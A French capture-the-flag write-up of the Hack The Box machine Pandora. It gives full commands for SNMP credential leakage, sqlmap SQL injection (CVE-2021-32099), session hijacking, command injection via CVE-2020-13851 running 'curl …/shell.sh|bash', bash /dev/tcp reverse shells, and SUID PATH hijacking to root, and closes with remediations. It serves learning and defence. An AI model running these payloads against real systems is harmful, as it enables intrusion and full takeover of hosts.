# Hack The Box — Pandora

> **OS :** Linux (Ubuntu 20.04)
> **Service clé :** Pandora FMS v7.0NG.742 (vhost interne, port 80)
> **Thème :** énumération SNMP, port forwarding SSH, SQLi non authentifiée (CVE-2021-32099), session hijacking, RCE (CVE-2020-13851), PATH hijacking via binaire SUID

## Vue d'ensemble

Le chemin de compromission se décompose en trois temps :

1. **Accès initial (SSH)** : un scan UDP révèle SNMP, qui expose en clair les identifiants de `daniel`. Ils fonctionnent en SSH.
2. **Pivot vers `matt`** : un vhost interne héberge Pandora FMS. Via du port forwarding, on exploite une injection SQL (CVE-2021-32099) pour récupérer un cookie de session valide de `matt`, puis une RCE (CVE-2020-13851) pour obtenir un shell.
3. **Escalade de privilèges** : le binaire SUID `pandora_backup` appelle `tar` sans chemin absolu. Un détournement de la variable `PATH` permet d'exécuter un shell en tant que `root`.

---

## 1. Reconnaissance

### 1.1 Scan TCP

```bash
┌─[dashboard@parrot]─[~]
└──╼ $nmap --open -p 22,80 -Pn -sC -sV 10.129.1.247
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-18 19:04 UTC
Nmap scan report for 10.129.1.247
Host is up (0.020s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 24:c2:95:a5:c3:0b:3f:f3:17:3c:68:d7:af:2b:53:38 (RSA)
|   256 b1:41:77:99:46:9a:6c:5d:d2:98:2f:c0:32:9a:ce:03 (ECDSA)
|_  256 e7:36:43:3b:a9:47:8a:19:01:58:b2:bc:89:f6:51:08 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Play | Landing
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.51 seconds
```

Deux ports TCP : SSH (22) et HTTP (80). La page web ne révèle rien d'exploitable.

### 1.2 Scan UDP et SNMP

L'absence de piste côté TCP invite à sonder l'UDP.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $nmap --open -sU 10.129.1.247
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-18 19:14 UTC
Nmap scan report for 10.129.1.247
Host is up (0.062s latency).
Not shown: 998 closed udp ports (port-unreach)
PORT    STATE         SERVICE
68/udp  open|filtered dhcpc
161/udp open          snmp

Nmap done: 1 IP address (1 host up) scanned in 1036.42 seconds
```

Le port **161/udp (SNMP)** est ouvert. On l'énumère avec les scripts Nmap.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $nmap -sU 10.129.1.247 -sC -sV -p 161
<snip>
|   1142: 
|     Name: host_check
|     Path: /usr/bin/host_check
|     Params: -u daniel -p HotelBabylon23
<snip>
| snmp-sysdescr: Linux pandora 5.4.0-91-generic #102-Ubuntu SMP Fri Nov 5 16:31:28 UTC 2021 x86_64
|_  System uptime: 4h15m44.75s (1534475 timeticks)
|_snmp-win32-software: ERROR: Script execution failed (use -d to debug)
Service Info: Host: pandora

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 85.05 seconds
```

SNMP expose la liste des processus en cours, et l'un d'eux (`host_check`) révèle des identifiants passés en ligne de commande : **`daniel:HotelBabylon23`**.

### 1.3 Accès SSH

On teste ces identifiants sur SSH.

```bash
┌─[✗]─[dashboard@parrot]─[~]
└──╼ $ssh daniel@10.129.1.247
daniel@10.129.1.247's password: 
Welcome to Ubuntu 20.04.3 LTS (GNU/Linux 5.4.0-91-generic x86_64)
<snip>
Last login: Wed Feb 18 16:06:07 2026 from 10.10.14.227
daniel@pandora:~$ 
```

L'accès fonctionne. À ce stade, `daniel` ne possède pas le flag utilisateur : il faut pivoter vers `matt`.

---

## 2. Pivot vers `matt`

### 2.1 Découverte du vhost interne

En énumérant le système, on repère un second site web et deux utilisateurs.

```bash
daniel@pandora:~$ ls /home
daniel  matt
daniel@pandora:~$ ls /var/www
html  pandora
daniel@pandora:~$ ls /var/www/pandora
index.html  pandora_console
```

La configuration Apache confirme qu'un vhost héberge Pandora FMS, lié à l'utilisateur `matt`, et qu'il n'écoute qu'en local (`localhost:80`).

```bash
daniel@pandora:~$ ls /etc/apache2/sites-enabled/
000-default.conf  pandora.conf
daniel@pandora:~$ cat /etc/apache2/sites-enabled/pandora.conf 
<VirtualHost localhost:80>
  ServerAdmin admin@panda.htb
  ServerName pandora.panda.htb
  DocumentRoot /var/www/pandora
  AssignUserID matt matt
  <Directory /var/www/pandora>
    AllowOverride All
  </Directory>
  ErrorLog /var/log/apache2/error.log
  CustomLog /var/log/apache2/access.log combined
</VirtualHost>
```

Le point important : le vhost écoute sur `localhost` et s'exécute avec l'identité de `matt` (`AssignUserID matt matt`). Il n'est donc pas accessible directement depuis l'extérieur.

### 2.2 Port forwarding

On met en place un tunnel SSH local pour rediriger le port 6677 de notre machine vers le port 80 interne de la cible.

```bash
┌─[✗]─[dashboard@parrot]─[~]
└──╼ $ssh -L 6677:127.0.0.1:80 daniel@10.129.1.247
daniel@pandora:~$ 
```

Tout le trafic envoyé sur `localhost:6677` est désormais transféré vers le site interne. On ajoute une entrée dans `/etc/hosts` pour résoudre le nom de domaine.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $sudo tail -1 /etc/hosts
[sudo] password for dashboard: 
127.0.0.1 pandora.local
```

![Accès à la console Pandora FMS via le tunnel](images/pandora-console.png)

Une fois sur le site, on relève la version de Pandora FMS : **`v7.0NG.742_FIX_PERL2020`**.

### 2.3 Injection SQL (CVE-2021-32099)

Cette version est vulnérable à plusieurs failles. La **CVE-2021-32099** rend la ressource `/include/chart_generator.php` sujette à une injection SQL **non authentifiée** via le paramètre `session_id`.

> Référence : [Sonar — Pandora FMS 742 Critical Code Vulnerabilities](https://www.sonarsource.com/blog/pandora-fms-742-critical-code-vulnerabilities-explained/)

On automatise l'exploitation avec `sqlmap`.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $sqlmap --url="http://pandora.local:6677/pandora_console/include/chart_generator.php?session_id=''" --current-db
<snip>
sqlmap identified the following injection point(s) with a total of 341 HTTP(s) requests:
---
Parameter: session_id (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
    Payload: session_id=-8531' OR 9488=9488#

    Type: error-based
    Title: MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: session_id=''' OR (SELECT 1882 FROM(SELECT COUNT(*),CONCAT(0x71766a7171,(SELECT (ELT(1882=1882,1))),0x716b627171,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- fGhn

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: session_id=''' AND (SELECT 7442 FROM (SELECT(SLEEP(5)))XBWX)-- uufL
---
[20:35:19] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu 19.10 or 20.10 or 20.04 (focal or eoan)
web application technology: Apache 2.4.41, PHP
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
[20:35:20] [INFO] fetching current database
[20:35:20] [INFO] retrieved: 'pandora'
current database: 'pandora'
```

La base courante est `pandora`. Plutôt que de chercher des identifiants (hashés), on vise les **sessions PHP** stockées en base, qui permettent un détournement de session direct. On liste les tables.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $sqlmap --url="http://pandora.local:6677/pandora_console/include/chart_generator.php?session_id=''" -D pandora --tables
```

La table `tsessions_php` est la bonne cible : on la vide.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $sqlmap --url="http://pandora.local:6677/pandora_console/include/chart_generator.php?session_id=''" -T tsessions_php --dump
<snip>
Database: pandora
Table: tsessions_php
[50 entries]
+----------------------------+-----------------------------------------------------+-------------+
| id_session                 | data                                                | last_active |
+----------------------------+-----------------------------------------------------+-------------+
| 09vao3q1dikuoi1vhcvhcjjbc6 | id_usuario|s:6:"daniel";                            | 163878355
<snip>
| g4e01qdgk36mfdh90hvcc54umq | id_usuario|s:4:"matt";alert_msg|a:0:{}new_chat|b:0; | 163879634
<snip>
```

### 2.4 Session hijacking

On repère une session associée à `matt` (l'utilisateur sous lequel tourne le vhost). On « active » ce session_id en le passant à la ressource vulnérable, puis on retourne sur la console : on est authentifié en tant que `matt`.

```
http://pandora.local:6677/pandora_console/include/chart_generator.php?session_id=g4e01qdgk36mfdh90hvcc54umq
```

Puis on revient sur `http://pandora.local:6677/pandora_console` : la session est ouverte.

### 2.5 RCE (CVE-2020-13851)

Authentifié, on exploite une seconde faille, la **CVE-2020-13851**, qui permet une exécution de commandes via le paramètre `target` d'une requête AJAX (déclenchée depuis l'onglet *Events*).

> Référence : [Core Security — Pandora FMS Community Multiple Vulnerabilities](https://www.coresecurity.com/core-labs/advisories/pandora-fms-community-multiple-vulnerabilities)

On intercepte la requête avec Burp Suite et on modifie le paramètre `target` pour y injecter notre commande.

```http
POST /pandora_console/ajax.php HTTP/1.1
Host: pandora.local:6677
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://pandora.local:6677/pandora_console/index.php?sec=eventos&sec2=operation/events/events
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Content-Length: 124
Origin: http://pandora.local:6677
DNT: 1
Connection: keep-alive
Cookie: PHPSESSID=vkb69dtpvi5uc9jhm16i0381t7

page=include%2fajax%2fevents&target=curl+10.10.14.227%3a7777%2fshell.sh%7cbash&response_id=1&perform_event_response=10000000
```

Le paramètre `target` exécute la commande fournie. Passer directement les commandes du reverse shell dans `target` n'a pas fonctionné (problèmes d'échappement). La méthode fiable consiste à héberger le shell et à le faire exécuter à distance.

On crée le script de reverse shell en local :

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Pandora]
└──╼ $cat shell.sh 
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.227/1337 0>&1
```

On l'héberge sur un serveur web :

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Pandora]
└──╼ $python3 -m http.server 7777
Serving HTTP on 0.0.0.0 port 7777 (http://0.0.0.0:7777/) ...
```

La valeur à donner à `target` (une fois décodée) est :

```bash
curl 10.10.14.227:7777/shell.sh|bash
```

On met un listener en écoute et on reçoit le shell.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $nc -lvnp 1337
Listening on 0.0.0.0 1337

Connection received on 10.129.1.247 58298
bash: cannot set terminal process group (1040): Inappropriate ioctl for device
bash: no job control in this shell
matt@pandora:/var/www/pandora/pandora_console$ 
matt@pandora:/var/www/pandora/pandora_console$ cat /home/matt/user.txt
ba2b3726a48c09471d0bbf0fd57b81b3
```

> **Flag utilisateur :** `ba2b3726a48c09471d0bbf0fd57b81b3`

---

## 3. Escalade de privilèges

### 3.1 Repérage du binaire SUID

On recherche les binaires avec le bit SUID.

```bash
matt@pandora:/home/matt$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/sudo
/usr/bin/pkexec
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/umount
/usr/bin/pandora_backup
/usr/bin/passwd
/usr/bin/mount
/usr/bin/su
/usr/bin/at
/usr/bin/fusermount
/usr/bin/chsh
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
```

Le binaire `/usr/bin/pandora_backup` est atypique et mérite l'attention.

```bash
matt@pandora:/home/matt$ /usr/bin/pandora_backup
tar: /root/.backup/pandora-backup.tar.gz: Cannot open: Permission denied
tar: Error is not recoverable: exiting now
PandoraFMS Backup Utility
Now attempting to backup PandoraFMS client
Backup failed!
Check your permissions!
```

Il utilise `tar` pour archiver un répertoire, mais échoue ici sur une erreur de permission.

### 3.2 Obtention d'un shell SSH stable

Le reverse shell de `matt` est instable et non interactif, ce qui gêne le débogage du binaire. On ajoute notre clé publique à `authorized_keys` pour obtenir une session SSH propre.

> Remarque : une tentative d'évasion via `at` ([GTFOBins](https://gtfobins.org/gtfobins/at/#shell)) n'a pas abouti ; l'ajout de clé SSH est la solution retenue.

On génère une paire de clés :

```bash
┌─[dashboard@parrot]─[~/.ssh]
└──╼ $ssh-keygen -t ed25519
┌─[dashboard@parrot]─[~/.ssh]
└──╼ $cat id_ed25519.pub
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEsuYqKGgdlvQCtNTdGy5saT1H1eZabB/8855kXXXXXX dashboard@parrot
```

On l'insère dans le `authorized_keys` de `matt` (depuis le shell de `matt`) :

```bash
matt@pandora:/home/matt/.ssh$ echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEsuYqKGgdlvQCtNTdGy5saT1H1eZabB/8855kXXXXXX dashboard@parrot" > authorized_keys
```

Puis on se connecte en SSH.

```bash
┌─[dashboard@parrot]─[~/.ssh]
└──╼ $ssh -i id_ed25519 matt@10.129.2.251
matt@pandora:~$
```

> **Note :** l'adresse IP a changé (`10.129.1.247` → `10.129.2.251`) à la suite d'un redémarrage de la machine.

### 3.3 Analyse du binaire avec `ltrace`

Depuis une session stable, le binaire s'exécute correctement et produit beaucoup de sortie.

```bash
matt@pandora:~$ /usr/bin/pandora_backup
<snip>
/var/www/pandora/pandora_console/ws.php
Backup successful!
Terminating program!
```

Pour comprendre son fonctionnement interne, on l'analyse avec `ltrace`.

```bash
matt@pandora:~$ ltrace /usr/bin/pandora_backup 
getuid()                                                 = 1000
geteuid()                                                = 1000
setreuid(1000, 1000)                                     = 0
puts("PandoraFMS Backup Utility"PandoraFMS Backup Utility
)                        = 26
puts("Now attempting to backup Pandora"...Now attempting to backup PandoraFMS client
)              = 43
system("tar -cvf /root/.backup/pandora-b"...tar: /root/.backup/pandora-backup.tar.gz: Cannot open: Permission denied
tar: Error is not recoverable: exiting now
 <no return ...>
--- SIGCHLD (Child exited) ---
<... system resumed> )                                   = 512
puts("Backup failed!\nCheck your permis"...Backup failed!
Check your permissions!
)             = 39
+++ exited (status 1) +++
```

Deux enseignements :

- l'erreur `Permission denied` sous `ltrace` vient du fait que lancer le binaire via `ltrace` fait perdre le SUID, donc l'accès à `/root` ;
- surtout, le binaire appelle **`tar` sans chemin absolu** via `system()`. C'est la porte ouverte à un **détournement de la variable `PATH`**.

### 3.4 PATH hijacking

Quand un programme invoque une commande sans chemin absolu (ici `tar`), le système la recherche dans les répertoires listés par la variable d'environnement `PATH`, de gauche à droite, et exécute la première correspondance trouvée.

L'idée : placer en tête de `PATH` un répertoire que l'on contrôle (par exemple `/tmp`), y déposer un exécutable nommé `tar` contenant notre reverse shell, puis lancer `pandora_backup`. Comme le binaire est SUID root, notre faux `tar` sera exécuté avec les privilèges de `root`.

```bash
matt@pandora:~$ cd /tmp
matt@pandora:/tmp$ nano tar
matt@pandora:/tmp$ cat tar
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.227/8888 0>&1
matt@pandora:/tmp$ chmod +x tar
matt@pandora:/tmp$ export PATH=/tmp:$PATH
matt@pandora:/tmp$ /usr/bin/pandora_backup
PandoraFMS Backup Utility
Now attempting to backup PandoraFMS client
```

On reçoit la connexion en tant que `root`.

```bash
┌─[✗]─[dashboard@parrot]─[~]
└──╼ $nc -lvnp 8888
Listening on 0.0.0.0 8888
Connection received on 10.129.2.251 52980
root@pandora:/tmp# cat /root/root.txt
a80f33046f646e769c6215484a00fc3d
```

> **Flag root :** `a80f33046f646e769c6215484a00fc3d`

---

## Récapitulatif

| Phase | Technique | Résultat |
|-------|-----------|----------|
| Reconnaissance | Scan TCP + UDP | SSH, HTTP, SNMP (161/udp) |
| Fuite d'identifiants | Énumération SNMP (processus `host_check`) | `daniel:HotelBabylon23` |
| Accès initial | Connexion SSH | Shell `daniel` |
| Découverte | Vhost interne Pandora FMS (localhost) | Port forwarding SSH |
| Injection SQL | CVE-2021-32099 (`session_id`) | Dump de `tsessions_php` |
| Session hijacking | Réutilisation du session_id de `matt` | Console authentifiée |
| RCE | CVE-2020-13851 (paramètre `target`) | Shell `matt` + flag utilisateur |
| Escalade | PATH hijacking sur `pandora_backup` (SUID) | Shell `root` + flag root |

## Remédiations

- Ne jamais passer d'identifiants en argument de ligne de commande : ils sont visibles de tout processus pouvant lire la table des processus, SNMP compris. Restreindre et authentifier correctement SNMP (communautés fortes, SNMPv3), ou le désactiver.
- Mettre à jour Pandora FMS : la version 742 cumule plusieurs CVE critiques (SQLi non authentifiée, RCE authentifiée).
- Dans le binaire `pandora_backup`, appeler `tar` par son chemin absolu (`/bin/tar`) et réinitialiser un `PATH` sûr avant tout appel à `system()`. De manière générale, éviter `system()` dans un binaire SUID ; préférer `execve` avec un environnement maîtrisé.
- Appliquer le principe du moindre privilège : un utilitaire de sauvegarde n'a pas besoin d'être SUID root pour écrire dans un répertoire dédié.
